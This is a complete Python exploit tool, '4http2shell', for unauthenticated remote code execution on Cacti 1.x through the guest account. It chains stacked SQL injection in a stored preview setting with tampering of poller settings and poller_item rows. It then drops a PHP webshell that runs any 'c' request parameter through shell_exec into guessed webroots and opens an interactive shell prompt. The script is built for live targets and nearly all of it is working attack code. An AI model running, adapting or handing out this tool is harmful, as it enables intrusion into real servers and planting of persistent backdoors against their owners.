#!/usr/bin/env python3
"""
4http2shell - unauthenticated RCE on Cacti 1.x through the guest account.

Hardened version of the 4HTTP2SHELL chain: it survives the things that make a
stock PoC fail on a live box, drops a PHP webshell into the webroot and proves
it over HTTP instead of trusting a stopwatch.

Chain and original research: ek0ms savi0r / Church of Malware.
Hardening, bypasses and this UI: thiscitze.
"""

from __future__ import annotations

import argparse
import base64
import json
import random
import string
import sys
import time
from contextlib import contextmanager
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import quote, urlsplit

import requests
import urllib3
from rich.align import Align
from rich.box import ROUNDED, SIMPLE_HEAVY
from rich.console import Console, Group
from rich.live import Live
from rich.panel import Panel
from rich.table import Table
from rich.text import Text
from rich.theme import Theme

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BRAND = "#c084fc"
OK = "#4ade80"
BAD = "#f87171"
WARN = "#fbbf24"
DIM = "#7c7c8a"

THEME = Theme(
    {
        "brand": f"bold {BRAND}",
        "ok": OK,
        "bad": BAD,
        "warn": WARN,
        "dim": DIM,
        "step": BRAND,
        "mono": "#e4e4e7",
        "frame": DIM,
    }
)

console = Console(theme=THEME, highlight=False)

GLYPHS = {
    "4": ["█   █", "█   █", "█ █ █", "█▀█ █", "    █", "    █"],
    "H": ["█   █", "█   █", "█▀▀▀█", "█   █", "█   █", "█   █"],
    "T": ["▀▀▀▀▀", "  █  ", "  █  ", "  █  ", "  █  ", "  █  "],
    "P": ["█▀▀▀█", "█   █", "█▀▀▀ ", "█    ", "█    ", "█    "],
    "2": ["█▀▀▀█", "    █", "▀▀▀▀▀", "█    ", "█    ", "█▄▄▄▄"],
    "S": ["█▀▀▀█", "█    ", "█▀▀▀█", "    █", "    █", "█▄▄▄█"],
    "E": ["█▀▀▀▀", "█    ", "█▀▀▀ ", "█    ", "█    ", "█▄▄▄▄"],
    "L": ["█    ", "█    ", "█    ", "█    ", "█    ", "█▄▄▄█"],
    " ": ["     ", "     ", "     ", "     ", "     ", "     "],
}

GRADIENT = ["#7c3aed", "#8b5cf6", "#a78bfa", "#c084fc", "#d8b4fe", "#e9d5ff"]

SHELL_PHP = """<?php
/* 4http2shell drop-in - by thiscitze */
header('Content-Type: text/plain; charset=utf-8');
$c = isset($_REQUEST['c']) && $_REQUEST['c'] !== '' ? $_REQUEST['c'] : 'id';
echo shell_exec($c . ' 2>&1');
"""


# --------------------------------------------------------------------------- ui
def banner() -> None:
    word = "4HTTP2SHELL" if console.width >= 76 else "4H2S"
    rows = ["" for _ in range(6)]
    for ch in word:
        g = GLYPHS.get(ch, GLYPHS[" "])
        for i in range(6):
            rows[i] += g[i] + " "

    block = Text()
    for i, row in enumerate(rows):
        block.append(row.rstrip() + "\n", style=f"bold {GRADIENT[i % 6]}")
        block.stylize("bold")

    console.print(Align.center(block))
    console.print(
        Align.center(
            Text.assemble(
                ("unauthenticated rce", f"bold {DIM}"),
                ("  ·  ", DIM),
                ("cacti 1.x", "brand"),
                ("  ·  ", DIM),
                ("guest account", f"bold {DIM}"),
            )
        )
    )
    console.print(Align.center(Text("by thiscitze", f"bold {BRAND}")))
    console.print()


def step(label: str) -> "contextmanager":
    @contextmanager
    def _cm():
        with console.status(f"[step]▸[/] {label}", spinner="dots12"):
            yield
        console.print(f"[ok]✓[/] {label}")

    return _cm()


def fail(msg: str, hint: str | None = None) -> None:
    console.print(f"\n[bad]✗[/] {msg}")
    if hint:
        console.print(f"  [dim]{hint}[/]")
    console.print()


# --------------------------------------------------------------------------- http
@dataclass
class Target:
    base: str
    os_kind: str
    timeout: tuple[int, int] = (12, 90)
    session: requests.Session = field(init=False)

    def __post_init__(self) -> None:
        self.base = self.base.rstrip("/")
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update(
            {
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
                ),
                "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
            }
        )

    def get(self, path: str, **kw) -> requests.Response:
        return self.session.get(self.base + path, timeout=self.timeout, **kw)

    def get_soft(self, path: str) -> requests.Response | None:
        try:
            return self.get(path)
        except requests.RequestException:
            return None

    def post(self, path: str, data: dict) -> requests.Response:
        return self.session.post(self.base + path, data=data, timeout=self.timeout)

    def reset_session(self) -> None:
        """Cacti caches read_config_option() per web session; a fresh guest
        session is required before the poller sees values we just wrote."""
        self.session.cookies.clear()
        try:
            self.get("/graph_view.php?action=preview&page=1")
        except requests.RequestException:
            pass


def grab_token(t: Target) -> tuple[str | None, str]:
    """Return (token, mode). mode='user' on the per-user profile path, else 'global'."""
    r = t.get_soft("/auth_profile.php?tab=general&header=false")
    body = r.text if r is not None else ""
    if "User Account Details" in body or "User Profile" in body:
        tok = extract_token(body)
        if tok:
            return tok, "user"

    pr = t.get_soft("/graph_view.php?action=preview&page=1&clear=1")
    p = pr.text if pr is not None else ""
    if "Preview Mode" in p:
        tok = extract_token(p)
        if tok:
            return tok, "global"
    return None, "none"


def extract_token(body: str) -> str | None:
    marker = "csrfMagicToken"
    i = body.find(marker)
    while i != -1:
        seg = body[i + len(marker) : i + 260]
        for delim in ("=",):
            if delim in seg:
                tail = seg.split(delim, 1)[1].lstrip()
                if tail and tail[0] in "'\"":
                    q = tail[0]
                    end = tail.find(q, 1)
                    if end > 0:
                        return tail[1:end]
        i = body.find(marker, i + 1)
    return None


def sqlate(v: str) -> str:
    return f"1;{v};-- "


def hexlit(s: str) -> str:
    return s.encode().hex()


# --------------------------------------------------------------------------- chain
class Exploit:
    def __init__(self, t: Target, args: argparse.Namespace) -> None:
        self.t = t
        self.a = args
        self.token = ""
        self.mode = "none"
        self.graph_id = args.graph_id
        self.scope = ""

    # -- setting write ------------------------------------------------------
    def set_value(self, value: str) -> None:
        if self.mode == "user":
            self.t.post(
                "/auth_profile.php?tab=general&action=update_data&header=false",
                {"__csrf_magic": self.token, "name": "preview_graphs_per_page", "value": value},
            )
            return
        self.t.post(
            "/graph_view.php?action=save&section=preview&header=false",
            {"__csrf_magic": self.token, "graphs": value},
        )

    def reset_setting(self) -> None:
        if self.mode == "user":
            self.t.get("/auth_profile.php?action=reset_default&name=preview_graphs_per_page&tab=general")
        else:
            self.set_value("20")
            self.fire()

    def fire(self) -> int:
        t0 = time.perf_counter()
        self.t.get("/graph_view.php?action=preview&page=1&clear=1")
        return int((time.perf_counter() - t0) * 1000)

    def realtime(self) -> int:
        t0 = time.perf_counter()
        self.t.get(
            f"/graph_realtime.php?action=init&local_graph_id={self.graph_id}&ds_step=1&size=90"
        )
        return int((time.perf_counter() - t0) * 1000)

    def exec_sql(self, statement: str) -> None:
        self.set_value(sqlate(statement))
        self.fire()

    # -- steps --------------------------------------------------------------
    def preflight(self) -> None:
        self.token, self.mode = grab_token(self.t)
        if not self.token:
            fail(
                "auth_profile.php did not return a profile page.",
                "guest account disabled, not Cacti 1.x, or the box is behind an auth proxy.",
            )
            raise SystemExit(2)

        if self.mode == "global":
            console.print(
                f"[warn]![/] auth_profile.php unreachable, using the global settings path "
                f"[dim](FILTER_VALIDATE_INT may truncate the payload)[/]"
            )

        pr = self.t.get_soft("/graph_view.php?action=preview&page=1&clear=1")
        if pr is None:
            fail("target did not answer.", "unreachable from here, or blocked.")
            raise SystemExit(7)
        preview = pr.text
        if "Preview Mode" not in preview:
            fail("guest session is live but the preview page does not render.", "guest lacks show_preview.")
            raise SystemExit(3)

        probe = self.t.get_soft("/lib/html_graph.php")
        if probe is not None and probe.status_code != 200:
            console.print("[warn]![/] lib/html_graph.php is not served, box may be 0.8.x")

        if not self.graph_id:
            import re

            m = re.search(r"(?:wrapper_|graph\.php\?local_graph_id=)(\d+)", preview)
            if m:
                self.graph_id = int(m.group(1))
                console.print(f"[dim]using local_graph_id={self.graph_id}[/]")

    def prove_sqli(self) -> None:
        self.reset_setting()
        base = int((self.fire() + self.fire()) / 2)
        self.set_value(sqlate(f"SELECT SLEEP({self.a.sleep})"))
        time.sleep(0.3)
        hit = int((self.fire() + self.fire()) / 2)

        tbl = Table(box=None, show_header=False, padding=(0, 2))
        tbl.add_column(style="dim")
        tbl.add_column(justify="right")
        tbl.add_row("baseline", f"{base} ms")
        tbl.add_row("injected", f"{hit} ms")
        console.print(tbl)

        if hit < self.a.sleep * 1000 * 0.6:
            fail(
                "no timing delta, the stored default never reaches the LIMIT.",
                "not this bug, or the settings write is blocked.",
            )
            raise SystemExit(4)

    def prepare(self) -> None:
        rt = self.a.rt_cache or ("C:/Windows/Temp" if self.a.os == "win" else "/tmp")
        self.exec_sql(f"REPLACE INTO settings (name, value) VALUES ('realtime_cache_path','{rt}')")
        console.print(f"  realtime_cache_path [dim]->[/] {rt}")

        if self.a.local_data_id:
            self.scope = f"local_data_id={self.a.local_data_id}"
        else:
            self.scope = (
                "local_data_id IN (SELECT dtr.local_data_id FROM data_template_rrd dtr "
                "INNER JOIN graph_templates_item gti ON gti.task_item_id=dtr.id "
                f"WHERE gti.local_graph_id={self.graph_id})"
            )

        self.exec_sql(
            "UPDATE data_local SET host_id=(SELECT host_id FROM poller_item "
            f"WHERE {self.scope} LIMIT 1) WHERE id IN (SELECT local_data_id FROM poller_item WHERE {self.scope})"
        )
        console.print("  data_local.host_id aligned with poller_item")

        self.t.reset_session()
        self.token, self.mode = grab_token(self.t)
        if not self.token:
            fail("guest session lost after the environment step.", "re-run with -A to check.")
            raise SystemExit(3)
        console.print("  session restarted so the config cache is fresh")

        # path_php_binary is cached per session: change it, restart the session,
        # then prove the poller actually executes before trusting it.
        if self.a.php_bin:
            candidates = [self.a.php_bin]
        elif self.a.os == "win":
            candidates = []
        else:
            candidates = ["/usr/bin/php", "/usr/local/bin/php", "/usr/bin/php8.2",
                          "/usr/bin/php8.1", "/usr/bin/php8.0", "/usr/bin/php8.3"]

        for binary in candidates:
            self.exec_sql(f"REPLACE INTO settings (name, value) VALUES ('path_php_binary','{binary}')")
            self.t.reset_session()
            self.token, self.mode = grab_token(self.t)
            if not self.token:
                raise SystemExit(3)
            if self.poller_execs():
                self.php_bin = binary
                console.print(f"  poller executes via [bold]{binary}[/]")
                return
            console.print(f"  {binary} did not execute")

        if candidates:
            fail("no php binary produced execution on the poller.", "pass -P with the right path.")
            raise SystemExit(6)

    def poller_execs(self) -> bool:
        self.exec_sql(f"UPDATE poller_item SET action=1, arg1='sleep 2' WHERE {self.scope}")
        self.fire()
        return self.realtime() > 1200

    # -- drop ---------------------------------------------------------------
    def drop_command(self, file: str) -> str:
        b64 = base64.b64encode(SHELL_PHP.encode()).decode()
        if self.a.os == "win":
            return (
                'powershell -NoProfile -c '
                f"\"[IO.File]::WriteAllBytes('{file}',[Convert]::FromBase64String('{b64}'))\""
            )
        # settings_user.value is varchar(2048) and the statement is hex encoded,
        # so the command has to stay under ~990 bytes: one base64 pass only.
        return f"printf %s '{b64}'|base64 -d>'{file}'"

    def webroots(self) -> list[str]:
        if self.a.webroot:
            w = self.a.webroot.rstrip("/")
            path = urlsplit(self.t.base).path.strip("/")
            if path and f"/{path}/" in w + "/":
                tail = w.split(f"/{path}/", 1)[1]
                parent, _, last = w.rpartition("/")
                return [(parent or "/", last)]
            return [(w, "")]
        path = urlsplit(self.t.base).path.strip("/")
        tail = f"/{path}" if path else ""
        if self.a.os == "win":
            return ["C:/xampp/htdocs" + tail, "C:/inetpub/wwwroot" + tail]
        roots = ["/var/www/html", "/var/www", "/srv/http", "/usr/share/cacti",
                 "/var/lib/cacti", "/opt/cacti", "/data"]
        # (filesystem dir, url suffix relative to the base path)
        dirs = [(r + tail, "") for r in roots]
        if path:
            dirs.append(("/" + path, ""))   # absolute app path, e.g. /cacti
        # Cacti keeps cache/ writable and web-reachable: same url suffix
        dirs += [(d, "cache") for d, _ in list(dirs)]
        dirs += [("/tmp", "")]
        return dirs

    def upload(self) -> str | None:
        shell_url = None
        origin = f"{urlsplit(self.t.base).scheme}://{urlsplit(self.t.base).netloc}"
        rel_dir = "/" + urlsplit(self.t.base).path.strip("/")
        rel_dir = "" if rel_dir == "/" else rel_dir
        verify = self.a.cmd or ("whoami & hostname" if self.a.os == "win" else "id; hostname")
        binaries: list[str | None] = [None]

        table = Table(box=SIMPLE_HEAVY, expand=False, border_style="frame", padding=(0, 1))
        table.add_column("webroot", style="mono", no_wrap=True)
        table.add_column("preview", justify="right", style="dim", min_width=8, no_wrap=True)
        table.add_column("realtime", justify="right", style="dim", min_width=9, no_wrap=True)
        table.add_column("fetch", justify="right", min_width=7, no_wrap=True)
        table.add_column("result", min_width=6, no_wrap=True)

        attempts: list[tuple[str, str, str, int, int]] = []

        with Live(table, console=console, refresh_per_second=8):
            for wr, suffix in self.webroots():
                file = f"{wr}/{suffix}/{self.a.shell_name}.php" if suffix else f"{wr}/{self.a.shell_name}.php"
                url_dir = ("/" + suffix) if suffix else ""
                command = self.drop_command(file)
                payload = f"UPDATE poller_item SET action=1, arg1=0x{hexlit(command)} WHERE {self.scope}"
                if len(payload) > 2000:
                    console.print(f"[warn]payload {len(payload)}B, over the 2048B setting width[/]")
                self.exec_sql(payload)
                fire_ms = self.fire()
                rt_ms = self.realtime()
                shown = file if len(file) <= 30 else "…" + file[-29:]
                attempts.append((file, url_dir, shown, fire_ms, rt_ms))

            # the poller lags well behind the request that queues the job: settle, flush, poll
            self.realtime()

            # the poller drains its queue slowly; sweep every candidate until one answers
            for _ in range(16):
                for file, url_dir, shown, fire_ms, rt_ms in attempts:
                    try:
                        r = self.t.get(f"{url_dir}/{self.a.shell_name}.php?c={quote(verify)}&_={random.randrange(10**6)}")
                    except requests.RequestException:
                        continue
                    body = r.text
                    if r.status_code == 200 and body.strip() and "<html" not in body.lower():
                        table.add_row(shown, f"{fire_ms}ms", f"{rt_ms}ms", f"{len(body)}B", "[ok]hit[/]")
                        self.last_output = body.strip()
                        return f"{self.t.base}{url_dir}/{self.a.shell_name}.php"
                # the poller stalls while we keep hitting the box: one request, then silence
                time.sleep(10)

            for file, url_dir, shown, fire_ms, rt_ms in attempts:
                table.add_row(shown, f"{fire_ms}ms", f"{rt_ms}ms", "0B", "[dim]404[/]")
        return None

    # -- interactive --------------------------------------------------------
    def shell(self, url: str) -> None:
        console.print(f"[dim]commands run through the dropped shell. 'exit' leaves.[/]\n")
        while True:
            try:
                cmd = console.input("[brand]shell ❯[/] ")
            except (EOFError, KeyboardInterrupt):
                console.print()
                return
            if cmd.strip() in {"exit", "quit", ":q"}:
                return
            if not cmd.strip():
                continue
            try:
                out = self.t.get(f"{urlsplit(url).path}?c={quote(cmd)}").text
            except Exception as exc:  # noqa: BLE001
                console.print(f"[bad]{exc}[/]")
                continue
            console.print(Panel(out.rstrip() or "[dim]<no output>[/]", box=ROUNDED, border_style="frame"))


# --------------------------------------------------------------------------- summary
def summary(a: argparse.Namespace, shell_url: str, output: str, elapsed: float) -> None:
    t = Table(box=None, show_header=False, padding=(0, 2))
    t.add_column(style="dim", justify="right")
    t.add_column(style="mono", overflow="fold")
    t.add_row("target", a.base)
    t.add_row("shell", f"[bold {BRAND}]{shell_url}[/]")
    t.add_row("verify", output.splitlines()[0] if output else "-")
    t.add_row("time", f"{elapsed:.1f}s")

    console.print()
    console.print(
        Panel(
            Group(
                Text("SHELL DROPPED", style=f"bold {OK}"),
                Text(""),
                t,
                Text(""),
                Text.assemble(
                    ("curl '", DIM),
                    (f"{shell_url}?c=id", f"bold {BRAND}"),
                    ("'", DIM),
                ),
                Text(""),
                Text(
                    "revert: UPDATE poller_item SET action=<original>, arg1=<original> "
                    f"WHERE local_data_id=<id>;",
                    style=DIM,
                ),
            ),
            box=ROUNDED,
            border_style=OK,
            padding=(1, 2),
        )
    )
    console.print()


PRECONDITIONS = [
    ("cacti 1.x", "the chain needs settings_user, lib/html_graph.php, graph_realtime.php"),
    ("guest account", "enabled. disabled by default since 0.8.7"),
]

SMOKE_TEST = "curl -sI https://target/cacti/graph_view.php | grep -i 'set-cookie: cacti='"

EXAMPLES = [
    ("-u <url>", "straight run, everything auto detected"),
    ("-u <url> -W <path>", "pin the webroot"),
    ("-u <url> --os win", "windows target"),
    ("-u <url> -A", "injection proof only, no write"),
    ("-u <url> -i", "land in a prompt against the shell"),
    ("", "no argument at all starts the wizard"),
]

OPTIONS = [
    ("-u, --url", "cacti base url, e.g. https://host/cacti"),
    ("-W, --webroot", "filesystem path of the webroot on the target"),
    ("--os unix|win", "target os, default unix"),
    ("-c, --cmd", "verification command, default id / whoami"),
    ("-g, --graph-id", "local_graph_id, auto detected"),
    ("-l, --local-data-id", "local_data_id, resolved from the graph"),
    ("-s, --sleep", "injection proof window, default 5s"),
    ("-P, --php-bin", "path_php_binary to force"),
    ("-R, --rt-cache", "realtime_cache_path to pin"),
    ("-n, --shell-name", "dropped file name"),
    ("-A, --stage-a", "prove the injection only"),
    ("-k, --keep-setting", "leave preview_graphs_per_page alone"),
    ("-i, --interactive", "prompt against the dropped shell"),
    ("-w, --wizard", "interactive setup"),
    ("--json", "emit a json line on success"),
]


def show_help() -> None:
    pre = Table.grid(padding=(0, 2))
    pre.add_column(style="brand", no_wrap=True)
    pre.add_column(style="mono", overflow="fold")
    for name, note in PRECONDITIONS:
        pre.add_row(name, note)

    console.print(
        Panel(
            Group(
                pre,
                Text(""),
                Text.assemble(("both must hold, neither can be bypassed", DIM)),
                Text(""),
                Text.assemble(("check first:  ", DIM), (SMOKE_TEST, "mono")),
            ),
            title="[warn]preconditions[/]",
            title_align="left",
            box=ROUNDED,
            border_style=WARN,
            padding=(0, 2),
        )
    )

    usage = Text.assemble(
        ("python 4http2shell.py ", "mono"),
        ("-u ", "brand"),
        ("<url>", "mono"),
        (" [options]", DIM),
    )
    console.print(
        Panel(usage, title="[brand]usage[/]", title_align="left", box=ROUNDED, border_style=BRAND, padding=(0, 2))
    )

    opt = Table(box=None, show_header=False, padding=(0, 2))
    opt.add_column(style="brand", no_wrap=True)
    opt.add_column(style="mono", overflow="fold")
    for flag, note in OPTIONS:
        opt.add_row(flag, note)
    console.print(Panel(opt, title="[dim]options[/]", title_align="left", box=ROUNDED, border_style=DIM, padding=(0, 1)))

    ex = Table.grid(padding=(0, 2))
    ex.add_column(style="mono", overflow="fold")
    ex.add_column(style="dim")
    for cmd, note in EXAMPLES:
        ex.add_row(cmd, note)
    console.print(Panel(ex, title="[dim]examples[/]", title_align="left", box=ROUNDED, border_style=DIM, padding=(0, 1)))
    console.print(Align.center(Text("thiscitze", f"bold {BRAND}")))
    console.print()


class HelpParser(argparse.ArgumentParser):
    def error(self, message: str) -> None:  # noqa: D401
        console.print()
        console.print(Panel(Text(message, style=BAD), border_style=BAD, box=ROUNDED, padding=(0, 2)))
        console.print(Align.center(Text.assemble(("run ", DIM), ("-h", "brand"), (" for options, or pass no argument for the wizard", DIM))))
        console.print()
        raise SystemExit(2)


def parse_args(argv: list[str]) -> argparse.Namespace:
    p = HelpParser(prog="4http2shell", add_help=False)
    p.add_argument("-h", "--help", action="store_true")
    p.add_argument("-u", "--url", dest="base", help="cacti base url, e.g. https://h/cacti")
    p.add_argument("-W", "--webroot", help="filesystem path of the webroot on the target")
    p.add_argument("--os", dest="os", choices=("unix", "win"), default="unix", help="target os (default unix)")
    p.add_argument("-c", "--cmd", help="verification command (default id / whoami)")
    p.add_argument("-g", "--graph-id", type=int, default=0, help="local_graph_id, auto-detected")
    p.add_argument("-l", "--local-data-id", type=int, default=0, help="local_data_id, resolved from the graph")
    p.add_argument("-s", "--sleep", type=int, default=5, help="injection proof window in seconds")
    p.add_argument("-P", "--php-bin", help="path_php_binary to use on the target")
    p.add_argument("-R", "--rt-cache", help="realtime_cache_path to pin on the target")
    p.add_argument("-n", "--shell-name", default="4h2s_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6)))
    p.add_argument("-A", "--stage-a", action="store_true", help="prove the sql injection only")
    p.add_argument("-k", "--keep-setting", action="store_true", help="do not restore preview_graphs_per_page")
    p.add_argument("-i", "--interactive", action="store_true", help="open a prompt against the dropped shell")
    p.add_argument("-w", "--wizard", action="store_true", help="interactive setup")
    p.add_argument("--json", action="store_true", help="print a json result line at the end")
    return p.parse_args(argv)


def wizard() -> argparse.Namespace:
    console.print(Panel(Text("no arguments, quick setup", f"bold {BRAND}"), box=ROUNDED, border_style=BRAND, padding=(0, 2)))

    while True:
        base = console.input(f"[{BRAND}]target url[/] [dim](https://host/cacti)[/] [brand]❯[/] ").strip()
        if base:
            break
        console.print(f"  [{BAD}]url is required[/]")

    webroot = console.input(f"[{BRAND}]webroot[/] [dim](optional, empty = walk candidates)[/] [brand]❯[/] ").strip()
    os_kind = console.input(f"[{BRAND}]target os[/] [dim](unix/win, empty = unix)[/] [brand]❯[/] ").strip().lower()
    os_kind = "win" if os_kind.startswith("w") else "unix"
    sleep = console.input(f"[{BRAND}]injection window[/] [dim](seconds, empty = 5)[/] [brand]❯[/] ").strip()
    interactive = console.input(f"[{BRAND}]open a prompt after success?[/] [dim](y/N)[/] [brand]❯[/] ").strip().lower().startswith("y")
    console.print()

    return argparse.Namespace(
        base=base,
        webroot=webroot or None,
        os=os_kind,
        cmd=None,
        graph_id=0,
        local_data_id=0,
        sleep=int(sleep) if sleep.isdigit() and int(sleep) > 0 else 5,
        php_bin=None,
        rt_cache=None,
        shell_name="4h2s_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6)),
        stage_a=False,
        keep_setting=False,
        interactive=interactive,
        json=False,
        help=False,
        wizard=False,
    )


def target_panel(a: argparse.Namespace) -> None:
    grid = Table.grid(padding=(0, 3))
    grid.add_column(style="dim", justify="right")
    grid.add_column(style="mono", overflow="fold")
    grid.add_row("target", a.base)
    grid.add_row("os", a.os)
    if a.webroot:
        grid.add_row("webroot", a.webroot)
    grid.add_row("shell", f"{a.shell_name}.php")
    console.print(Panel(grid, box=ROUNDED, border_style=DIM, padding=(0, 2)))
    console.print()


def main(argv: list[str] | None = None) -> int:
    banner()
    started = time.perf_counter()

    raw = argv if argv is not None else sys.argv[1:]
    if not raw:
        if console.is_terminal:
            a = wizard()
        else:
            show_help()
            return 2
    else:
        a = parse_args(raw)
        if a.wizard:
            a = wizard()
        elif a.help or not a.base:
            show_help()
            return 0

    target_panel(a)

    target = Target(a.base, a.os)
    ex = Exploit(target, a)

    try:
        with step("preflight: guest session, csrf, preview"):
            ex.preflight()

        with step(f"sql injection: stacked statement, {a.sleep}s window"):
            ex.prove_sqli()

        if a.stage_a:
            console.print("\n[ok]✓[/] injection confirmed, stopping at --stage-a\n")
            return 0

        if not ex.graph_id:
            fail("no local_graph_id.", "pass -g/--graph-id")
            return 5

        with step("environment: realtime cache, host alignment"):
            ex.prepare()

        with step("upload: write shell, verify over http"):
            shell_url = ex.upload()

        if not shell_url:
            fail(
                "the file never came back over http.",
                "pass -W with the real webroot, and -P if the poller cannot find php.",
            )
            return 6

        summary(a, shell_url, getattr(ex, "last_output", ""), time.perf_counter() - started)
        if not a.keep_setting:
            ex.reset_setting()
        if a.interactive:
            ex.shell(shell_url)
        if a.json:
            print(json.dumps({"url": shell_url, "output": getattr(ex, "last_output", "")}))
        return 0

    except KeyboardInterrupt:
        console.print("\n[dim]interrupted[/]")
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
